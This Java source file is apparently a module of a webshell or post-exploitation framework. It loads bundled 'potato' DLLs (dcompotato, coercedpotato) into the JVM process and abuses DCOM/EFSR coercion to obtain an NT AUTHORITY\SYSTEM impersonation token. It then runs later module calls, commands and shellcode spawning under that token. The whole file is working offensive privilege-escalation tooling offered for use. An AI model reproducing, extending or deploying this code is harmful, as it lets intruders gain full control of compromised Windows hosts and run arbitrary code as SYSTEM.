package zq7kx.modules;

import java.io.File;
import java.io.FileOutputStream;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/**
 * ws-next runtime module: in-process elevated SYSTEM token context (glutton-style).
 *
 * `prepare` maps the bundled glutton native potato DLL (dcompotato / coercedpotato) inside the
 * current JVM process, asks it to trigger DCOM/EFSR SYSTEM impersonation, and registers the
 * resulting impersonation token handle with the native helper. WsRuntime.call() then wraps every
 * subsequent module invocation with ImpersonateLoggedOnUser/RevertToSelf, and process creation
 * (CmdExec + ShellcodeModule spawn) uses CreateProcessAsUserW with a primary token derived from
 * the active context. `release` drops the context.
 */
public class TokenManagerModule {

    private static final Object LOCK = new Object();
    private static boolean nativeTried = false;
    private static String nativeError = "";

    /*__NATIVE_DLL_B64_START__*/
    private static final String[] NATIVE_B64 = new String[] {
        "",
    };
    /*__NATIVE_DLL_B64_END__*/

    private static volatile String activeTool = "";
    private static volatile String activeContextId = "";
    private static volatile String activePrincipal = "";
    private static volatile String activeHandle = "";
    private static volatile String activeRaw = "";

    private static native String callDllRunNative(String dllPath, String jsonArgs);
    private static native boolean registerTokenNative(String handleHex, String contextId);
    private static native boolean impersonateNative();
    private static native void revertNative();
    private static native boolean releaseTokenNative();
    private static native boolean hasTokenNative();
    private static native String currentUserNative();
    private static native Object[] runArgvNative(String[] argv, String workdir, int timeoutMs);

    private static boolean isWindowsX64() {
        String os = System.getProperty("os.name", "").toLowerCase();
        String arch = System.getProperty("os.arch", "").toLowerCase();
        return os.contains("windows") && (arch.equals("amd64") || arch.equals("x86_64"));
    }

    private static synchronized void ensureNative() {
        if (nativeTried) {
            if (nativeError.length() > 0) throw new IllegalStateException(nativeError);
            return;
        }
        nativeTried = true;
        try {
            if (!isWindowsX64()) {
                throw new IllegalStateException("token manager native helper requires Windows x64 JVM (current: "
                        + System.getProperty("os.name", "") + "/" + System.getProperty("os.arch", "") + ")");
            }
            byte[] dll = loadNativeAsset();
            File dir = new File(System.getProperty("java.io.tmpdir", "."));
            // Deterministic name so ShellcodeModule shares the same loaded DLL image / token globals.
            File f = new File(dir, "cache_x64_" + dll.length + ".dll");
            if (!f.isFile() || f.length() != dll.length) {
                File tmp = new File(dir, f.getName() + "." + System.nanoTime() + ".tmp");
                FileOutputStream fos = new FileOutputStream(tmp);
                try {
                    fos.write(dll);
                } finally {
                    try {
                        fos.close();
                    } catch (Throwable ignore) {
                    }
                }
                if (!tmp.renameTo(f)) {
                    // Another thread/process may have created it first (or target file is locked).
                    if (!f.isFile() || f.length() != dll.length) {
                        tmp.delete();
                        throw new IllegalStateException("cannot stage native helper: " + f.getAbsolutePath());
                    }
                    tmp.delete();
                }
            }
            try {
                System.load(f.getAbsolutePath());
            } catch (UnsatisfiedLinkError ule) {
                String m = String.valueOf(ule.getMessage());
                if (m == null || m.indexOf("already loaded") < 0) throw ule;
            }
        } catch (Throwable t) {
            nativeError = "token manager native helper load failed: " + t;
            throw new IllegalStateException(nativeError);
        }
    }

    private static byte[] loadNativeAsset() throws Exception {
        byte[] shared = zq7kx.WsRuntime.asset("lib64.dat");
        if (shared != null && shared.length > 0) return shared;
        String b64 = NATIVE_B64.length == 1 ? NATIVE_B64[0] : joinChunks();
        byte[] packed = zq7kx.Wb64.decode(b64);
        java.util.zip.GZIPInputStream gis = new java.util.zip.GZIPInputStream(
                new java.io.ByteArrayInputStream(packed));
        java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = gis.read(buf)) != -1) {
            if (n > 0) bos.write(buf, 0, n);
        }
        gis.close();
        return bos.toByteArray();
    }

    private static String joinChunks() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < NATIVE_B64.length; i++) sb.append(NATIVE_B64[i]);
        return sb.toString();
    }

    public Object info(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        boolean supported = isWindowsX64();
        out.put("success", Boolean.TRUE);
        out.put("module", "tokenmanager");
        out.put("typeName", "TokenManagerModule");
        out.put("supported", Boolean.valueOf(supported));
        out.put("tools", new String[] {"auto", "dcompotato", "coercedpotato"});
        out.put("methods", new String[] {"info", "status", "prepare", "release"});
        out.put("active", Boolean.valueOf(activeContextId.length() > 0));
        if (!supported) {
            out.put("reason", "token manager requires Windows x64 JVM");
        } else {
            out.put("reason", "in-process elevated SYSTEM token context (glutton-style, JVM-process wide)");
        }
        return out;
    }

    public Object status(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        try {
            ensureNative();
            fillStatus(out);
            out.put("success", Boolean.TRUE);
        } catch (Throwable t) {
            out.put("success", Boolean.FALSE);
            out.put("error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    private void fillStatus(Map<String, Object> out) {
        boolean token = false;
        try {
            token = hasTokenNative();
        } catch (Throwable ignore) {
        }
        out.put("active", Boolean.valueOf(activeContextId.length() > 0 && token));
        out.put("tool", activeTool);
        out.put("contextId", activeContextId);
        out.put("principal", activePrincipal);
        out.put("tokenHandle", activeHandle);
        if (token) {
            String cur = "";
            try {
                if (impersonateNative()) {
                    try {
                        cur = currentUserNative();
                    } finally {
                        revertNative();
                    }
                }
            } catch (Throwable ignore) {
            }
            if (cur != null && cur.length() > 0) out.put("currentUser", cur);
        }
    }

    public Object list(Map args) {
        return status(args);
    }

    public Object prepare(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        try {
            ensureNative();
            synchronized (LOCK) {
                if (activeContextId.length() > 0 && hasTokenNative()) {
                    out.put("success", Boolean.TRUE);
                    out.put("alreadyActive", Boolean.TRUE);
                    out.put("message", "SYSTEM 上下文已处于启用状态");
                    fillStatus(out);
                    return out;
                }
                String tool = strArg(args, new String[] {"tool", "mode", "name"}, "auto").toLowerCase();
                List<String> tools = new ArrayList<String>();
                if (tool.length() == 0 || tool.equals("auto")) {
                    tools.add("dcompotato");
                    tools.add("coercedpotato");
                } else if (tool.equals("dcom") || tool.equals("dcompotato")) {
                    tools.add("dcompotato");
                } else if (tool.equals("coerced") || tool.equals("coercedpotato")) {
                    tools.add("coercedpotato");
                } else {
                    out.put("success", Boolean.FALSE);
                    out.put("error", "unsupported tool: " + tool + " (auto|dcompotato|coercedpotato)");
                    return out;
                }
                String ctxId = "ctx" + Long.toHexString(System.nanoTime()) + Long.toHexString(System.currentTimeMillis());
                StringBuilder logs = new StringBuilder();
                for (int i = 0; i < tools.size(); i++) {
                    String t = tools.get(i);
                    String asset = t + "_x64.dll";
                    byte[] dll = zq7kx.WsRuntime.asset(asset);
                    if (dll == null || dll.length == 0) {
                        logs.append("[").append(t).append("] asset missing: ").append(asset).append("\n");
                        continue;
                    }
                    String dllPath;
                    try {
                        dllPath = stageDll(t, dll);
                    } catch (Throwable te) {
                        logs.append("[").append(t).append("] stage failed: ").append(te).append("\n");
                        continue;
                    }
                    String req = "{\"mode\":\"prepare_context\",\"contextId\":\"" + ctxId + "\"}";
                    String resp = callDllRunNative(dllPath, req);
                    if (resp == null) resp = "";
                    logs.append("[").append(t).append("] ").append(resp).append("\n");
                    if (resp.indexOf("\"success\":true") >= 0) {
                        String handle = extractValue(resp, "tokenHandle=", false);
                        if (handle.length() > 0 && registerTokenNative(handle, ctxId)) {
                            activeTool = t;
                            activeContextId = ctxId;
                            activeHandle = handle;
                            activeRaw = resp;
                            activePrincipal = extractValue(resp, "principal=", true).replace("\\\\", "\\");
                            if (activePrincipal.length() == 0) activePrincipal = "NT AUTHORITY\\SYSTEM";
                            out.put("success", Boolean.TRUE);
                            out.put("active", Boolean.TRUE);
                            out.put("tool", t);
                            out.put("contextId", ctxId);
                            out.put("principal", activePrincipal);
                            out.put("tokenHandle", handle);
                            out.put("log", resp);
                            String cur = "";
                            try {
                                if (impersonateNative()) {
                                    try {
                                        cur = currentUserNative();
                                    } finally {
                                        revertNative();
                                    }
                                }
                            } catch (Throwable ignore) {
                            }
                            if (cur != null && cur.length() > 0) out.put("currentUser", cur);
                            out.put("message", "SYSTEM 上下文已启用");
                            return out;
                        }
                        logs.append("[").append(t).append("] tokenHandle register failed: ").append(handle).append("\n");
                    }
                }
                out.put("success", Boolean.FALSE);
                out.put("error", "提权上下文创建失败（目标进程可能缺少 SeImpersonatePrivilege）");
                out.put("log", logs.toString());
                out.put("message", out.get("error"));
            }
        } catch (Throwable t) {
            out.put("success", Boolean.FALSE);
            out.put("error", "prepare failed: " + String.valueOf(t.getMessage()));
            out.put("message", out.get("error"));
        }
        return out;
    }

    public Object release(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        try {
            ensureNative();
            synchronized (LOCK) {
                releaseTokenNative();
                String prev = activeContextId;
                activeTool = "";
                activeContextId = "";
                activePrincipal = "";
                activeHandle = "";
                activeRaw = "";
                out.put("success", Boolean.TRUE);
                out.put("active", Boolean.FALSE);
                out.put("released", Boolean.TRUE);
                out.put("contextId", prev);
                out.put("message", "SYSTEM 上下文已释放");
            }
        } catch (Throwable t) {
            out.put("success", Boolean.FALSE);
            out.put("error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    public Object stop(Map args) {
        return release(args);
    }

    public Object release_elevated_context(Map args) {
        return release(args);
    }

    /** Called by WsRuntime.call() before invoking any other module. */
    public static boolean enter() {
        if (activeContextId.length() == 0) return false;
        try {
            return impersonateNative();
        } catch (Throwable t) {
            return false;
        }
    }

    /** Called by WsRuntime.call() after the module method returns or throws. */
    public static void leave() {
        try {
            revertNative();
        } catch (Throwable ignore) {
        }
    }

    /** Called by CmdExec via reflection: run argv under the active SYSTEM token. */
    public static Object[] runArgvIfElevated(String[] argv, String workdir, int timeoutMs) throws Exception {
        if (activeContextId.length() == 0 || argv == null || argv.length == 0) return null;
        ensureNative();
        if (!hasTokenNative()) return null;
        return runArgvNative(argv, workdir == null ? "" : workdir, timeoutMs);
    }

    private static String stageDll(String tool, byte[] dll) throws Exception {
        File dir = new File(System.getProperty("java.io.tmpdir", "."));
        File f = new File(dir, "zq7kx_" + tool + "_x64_" + dll.length + ".dll");
        if (!f.isFile() || f.length() != dll.length) {
            File tmp = new File(dir, f.getName() + "." + System.nanoTime() + ".tmp");
            FileOutputStream fos = new FileOutputStream(tmp);
            try {
                fos.write(dll);
            } finally {
                try {
                    fos.close();
                } catch (Throwable ignore) {
                }
            }
            if (!tmp.renameTo(f)) {
                if (!f.isFile() || f.length() != dll.length) {
                    tmp.delete();
                    throw new IllegalStateException("cannot stage " + f.getAbsolutePath());
                }
                tmp.delete();
            }
        }
        return f.getAbsolutePath();
    }

    private static String extractValue(String src, String key, boolean allowSpace) {
        if (src == null) return "";
        int i = src.indexOf(key);
        if (i < 0) return "";
        int j = i + key.length();
        while (j < src.length() && (src.charAt(j) == ' ' || src.charAt(j) == '"')) j++;
        int k = j;
        while (k < src.length()) {
            char c = src.charAt(k);
            if (c == '|' || c == '"' || c == '\n' || c == '\r'
                    || (!allowSpace && (c == ' ' || c == '\t')) || c == '}') {
                break;
            }
            k++;
        }
        return src.substring(j, k).trim();
    }

    private static String strArg(Map args, String[] keys, String def) {
        if (args == null) return def;
        for (int i = 0; i < keys.length; i++) {
            Object v = args.get(keys[i]);
            if (v != null && String.valueOf(v).trim().length() > 0) {
                return String.valueOf(v).trim();
            }
        }
        return def;
    }
}
